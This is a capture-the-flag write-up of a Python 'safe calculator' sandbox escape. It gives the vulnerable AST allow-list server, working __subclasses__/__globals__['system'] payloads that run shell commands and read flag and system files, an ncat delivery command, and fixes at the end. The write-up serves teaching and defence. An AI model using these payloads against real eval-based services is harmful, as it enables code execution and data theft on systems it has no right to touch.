# Alphactf — alla hassiba (Misc, 500 pts)

## 1. First look at the challenge

The description said:

> alla hassiba bassita

Which is basically “the calculator is simple.”

After extracting the archive, there was only one file:

```bash
$ tar -xzf misc_alla-hassiba.tar.gz
$ find . -type f
./misc_alla-hassiba/server.py
```

The whole challenge is this small Python service:

```python
#!/usr/bin/env python3
import ast
import sys

BANNER = r"""
           _            _       _
  ___ __ _| | ___ _   _| | __ _| |_ ___  _ __
 / __/ _` | |/ __| | | | |/ _` | __/ _ \| '__|
| (_| (_| | | (__| |_| | | (_| | || (_) | |
 \___\__,_|_|\___|\__,_|_|\__,_|\__\___/|_|    safe calculator v1.0

 Give me a math expression and I'll compute it.
"""

ALLOWED = (
    ast.Expression,
    ast.Constant,
    ast.UnaryOp, ast.UAdd, ast.USub, ast.Invert,
    ast.BinOp, ast.Add, ast.Sub, ast.Mult, ast.Div,
    ast.FloorDiv, ast.Mod, ast.Pow,
    ast.BitXor, ast.BitAnd, ast.BitOr, ast.LShift, ast.RShift,
    ast.Tuple, ast.List, ast.Load,
    ast.Subscript, ast.Index, ast.Slice,
    ast.Call,
    ast.Attribute,
)


def check(node):
    for n in ast.walk(node):
        if not isinstance(n, ALLOWED):
            raise ValueError(f"forbidden: {type(n).__name__}")


def main():
    print(BANNER)
    try:
        expr = input("calc> ")
    except EOFError:
        return

    try:
        tree = ast.parse(expr, mode="eval")
        check(tree)
    except SyntaxError:
        print("that's not valid math.")
        return
    except ValueError as e:
        print(e)
        return

    env = {"__builtins__": {}}
    try:
        result = eval(compile(tree, "<calc>", "eval"), env, {})
        print("=", result)
    except Exception as e:
        print(f"error: {type(e).__name__}: {e}")


if __name__ == "__main__":
    main()
```

At first glance it looks safe:

- The input is parsed with `ast.parse(..., mode="eval")`.
- Every AST node is checked against an allow-list.
- `eval()` gets `env = {"__builtins__": {}}`, so built-ins are supposed to be gone.

The important detail is what the allow-list still contains:

```python
ast.Call,
ast.Attribute,
ast.Subscript,
```

That combination is enough to escape the sandbox.

---

## 2. Why the obvious ideas fail

The first things you normally try in a Python sandbox are names like:

```python
__import__("os").system("sh")
open("flag.txt").read()
__builtins__
```

But none of those work here, because the parser produces `ast.Name` nodes for identifiers, and `ast.Name` is **not** in `ALLOWED`.

For example:

```text
calc> __import__("os")
forbidden: Name
```

So we cannot write a bare variable name. We have to build everything from literals and attributes.

That is where `ast.Call` + `ast.Attribute` + `ast.Subscript` becomes interesting.

---

## 3. The intended sandbox escape

Even without names, we can start from a literal:

```python
()
```

`()` is a tuple literal, so it becomes an `ast.Tuple` / `ast.Constant`-ish expression that is allowed.

From there we can walk Python’s object model:

```python
().__class__          # tuple class
().__class__.__base__ # object
```

Then:

```python
().__class__.__base__.__subclasses__()
```

gives us the list of every class that is currently a subclass of `object`.

Because `ast.Subscript` and `ast.Call` are allowed, we can take one of those classes:

```python
().__class__.__base__.__subclasses__()[INDEX]
```

The classic target is `os._wrap_close`, because its `__init__` function has a `__globals__` dictionary pointing to the `os` module globals:

```python
().__class__.__base__.__subclasses__()[INDEX]
.__init__.__globals__["system"]
```

And then just call it:

```python
().__class__.__base__.__subclasses__()[INDEX]
.__init__.__globals__["system"]("id; ls; cat flag.txt")
```

`system` executes a shell command and prints the output directly to the server’s stdout, which is our socket.

---

## 4. Local test

Locally, the Python version was 3.14.8, and `os._wrap_close` was at index `167`.

I tested:

```python
().__class__.__base__.__subclasses__()[167].__init__.__globals__["system"]("id; ls -la; cat /etc/hostname")
```

and got the local user info, directory listing, and hostname. So the escape worked.

The exact payload was:

```python
().__class__.__base__.__subclasses__()[167].__init__.__globals__["system"]("id; ls -la; cat /etc/hostname")
```

At this point the challenge was basically solved, except for one problem: the remote Python process does not necessarily have the same classes in the same order.

---

## 5. Problem: the index is environment-dependent

My first remote attempt used index `167`, which worked locally.

It did not work remotely.

The remote process had **226** subclasses, while my local run had a different number (the local server run had 214 in one test, and a plain Python process had 178). The index of `_wrap_close` depends on which modules are imported and in which order the classes are created.

On the remote, index `167` was actually `itertools.compress`:

```text
calc> ().__class__.__base__.__subclasses__()[167].__name__
= compress
```

So the payload failed because `itertools.compress.__init__` does not give us `os` globals.

That was the main “gotcha” of the challenge.

---

## 6. Finding the right class index remotely

The nice thing is that once we have `().__class__.__base__.__subclasses__()`, we can also read each class’s `__name__`:

```python
().__class__.__base__.__subclasses__()[i].__name__
```

Because `ast.Attribute` is allowed, this is a valid expression for the calculator.

So I enumerated the indices one by one:

```python
().__class__.__base__.__subclasses__()[0].__name__
().__class__.__base__.__subclasses__()[1].__name__
().__class__.__base__.__subclasses__()[2].__name__
...
```

The remote had 226 classes. The class I wanted was:

```text
calc> ().__class__.__base__.__subclasses__()[159].__name__
= _wrap_close
```

So on the remote:

```python
INDEX = 159
```

`os._wrap_close` was at index `159`.

### What I tried while enumerating

The enumeration itself had some annoying networking issues, which are worth mentioning:

- A direct Python `ssl` connection failed with:

  ```text
  ssl.SSLEOFError: [SSL: UNEXPECTED_EOF_WHILE_READING] EOF occurred in violation of protocol
  ```

  This was probably an environment/NAT64/TLS quirk on my side, not a problem with the challenge.

- `ncat --ssl` worked, and forcing IPv6 with `ncat -6 --ssl` was the reliable option for me.

- My first enumeration script used 40 parallel connections. That produced a lot of:

  ```text
  Ncat: Input/output error.
  ```

  and many empty results.

- Reducing the concurrency and keeping the input open a little longer fixed it. I ended up probing with a small number of connections, waiting about a second per request, and retrying the failed indices.

This was the “boring but important” part: the exploit was already known, I just had to find the correct class index for the remote interpreter.

---

## 7. Final exploit

The remote command was:

```python
().__class__.__base__.__subclasses__()[159].__init__.__globals__["system"]("id; pwd; ls -la; cat flag* /flag* /app/flag* 2>/dev/null")
```

Sent with:

```bash
expr='().__class__.__base__.__subclasses__()[159].__init__.__globals__["system"]("id; pwd; ls -la; cat flag* /flag* /app/flag* 2>/dev/null")'

(printf '%s\n' "$expr"; sleep 2) | ncat -6 --ssl misc-calculator.challs.alphabit.club 9305
```

Output:

```text
calc> uid=10001 gid=10001 groups=10001
/tmp/calc.cdJcST
total 32
drwx------   2 10001 10001  4096 Dec 10 21:29 .
drwxrwxrwx 477 root  root  20480 Dec 10 21:29 ..
-rw-r--r--   1 10001 10001    41 Dec 10 21:29 flag.txt
Alphactf{gg_you_broke_up_the_calculator}
= 256
```

The `= 256` at the end is just the return value of `os.system()`.

---

## 8. Why the sandbox failed

The service tried to prevent dangerous AST nodes, but it allowed exactly the three nodes needed for a classic Python object-graph escape:

- `ast.Attribute` lets us do `.__class__`, `.__base__`, `.__subclasses__`, `.__init__`, `.__globals__`.
- `ast.Call` lets us call the resulting function.
- `ast.Subscript` lets us pick a class by index and access `__globals__["system"]`.

The empty `__builtins__` dictionary never mattered, because we never used the built-ins directly. We reached the `os` module through the globals of a function that was already loaded by the interpreter.

---

## 9. How to fix it

For a real “safe calculator”, do not use `eval()` with a partial AST allow-list.

Better options:

1. Use `ast.literal_eval()` if only literals are needed.
2. Or parse the expression and allow only numeric operations, with explicit type checks.
3. Do not allow `ast.Call`, `ast.Attribute`, or `ast.Subscript` for a calculator.
4. If untrusted code must be evaluated, run it in a separate process/container with no secrets, no network, and strict resource limits. Python-level sandboxing is hard to get right.

A calculator only needs numbers and arithmetic operators. There is no reason to allow attribute access or function calls.

---

## 10. Flag

```text
Alphactf{gg_you_broke_up_the_calculator}
```

---

## TL;DR

```python
().__class__.__base__.__subclasses__()[159].__init__.__globals__["system"]("cat flag*")
```

The index `159` was `os._wrap_close` on the remote instance. If you reproduce this and the index is different, enumerate `.__name__` until you find `_wrap_close`.

---

## Files

- `scripts/solve_alla_hassiba.sh` — small convenience solver.

```bash
./scripts/solve_alla_hassiba.sh
# or, if _wrap_close is at a different index:
IDX=159 ./scripts/solve_alla_hassiba.sh
```
